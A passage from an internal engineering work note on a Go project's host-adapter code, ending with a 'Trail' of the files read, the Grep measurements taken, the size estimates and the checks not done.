- C4-13's rest (`closed_points`, `turn_unit`, A39 controls, `probe --stale`): stays with C4-13.
- `channels` and `dimensions` in adapter.go: package lists, not per harness.

### Trail
- Read (r4): brief dhk4.brief.md and the Lead's four additions; main draft r3 and the N1b part whole; e0-hooks.md whole; owner-words W-10, W-11, W-113, W-114, W-340, W-523PKP, W-546PKP, W-619LOQ, W-661LOQ, W-662LOQ; factory/RULES.md Universality, One action, Continuity, Changing; frame draft 60-99, 167-174; part3b C4-13 whole card; archive unknown-harness-profile draft heads; adapter.go 1-719; launch.go 60-250; grant.go 1-145; claude-code.yaml, codex.yaml; START.md; assignments.yaml 75-155; free-stages.yaml `free_onboard` row; rows/package.go 70-110; project.go 85-125; adapter_test.go 225-251.
- Measured (Grep, counts above): FACTORY_HOST_PROFILE sites; the readers pattern; `hostadapter.` callers outside the package; `Launch.Env` is `json:"-"`; mechanisms.json names host_adapter only in prose.
- Estimates (no shell): line counts; size by Grep -U count of `[\s\S]` plus non-ASCII; `wc -c` by the Lead.
- Not done: the stub host's code in launch_test.go beyond its env names; run.go's road choice beyond `Subagents`' caller; W-652LOQ's record not opened (cited from FACTORY.md's `onboarding_version` row).
